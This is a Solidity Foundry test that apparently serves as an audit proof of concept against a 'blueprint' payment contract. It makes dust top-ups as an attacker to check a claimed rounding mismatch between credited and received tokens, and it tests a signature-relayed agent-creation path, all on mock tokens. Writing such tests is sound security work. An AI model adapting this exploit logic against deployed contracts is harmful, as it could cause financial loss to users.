// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9010_L09_r1 is ExhibitHarness {
    address constant FEE = address(0xFEE);
    address constant ATTACKER = address(0xBEEF);
    uint256 constant SIGNER_PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _victim(address(0xCAFE));
        _protocol(address(blueprint));

        _setup();

        // Attacker dust top-ups
        vm.startPrank(ATTACKER);
        for (uint256 i = 0; i < 10; i++) {
            blueprint.userTopUp(address(mockToken), 1);
        }
        vm.stopPrank();

        uint256 credited = blueprint.userTopUpMp(ATTACKER, address(mockToken));
        uint256 received = mockToken.balanceOf(FEE);

        // Claimed bug: truncation makes credited diverge from received.
        // With exact accounting this assertion fails (no vulnerability).
        assertTrue(credited != received, "no divergence: accounting is exact");

        // Signature-relayed spend path
        address signer = vm.addr(SIGNER_PK);
        _fundAndApprove(signer);
        bytes32 pid = keccak256("proj-l09");
        string memory prop = "proposal";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(pid, prop, url);

        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(mockToken), sig);

        // Signature path must not consume userTopUpMp
        assertEq(blueprint.userTopUpMp(signer, address(mockToken)), 0, "sig path consumed topup");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE);
        _fundAndApprove(ATTACKER);
    }

    function _fundAndApprove(address who) private {
        mockToken.mint(who, 1000e18);
        vm.prank(who);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(bytes32 pid, string memory prop, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
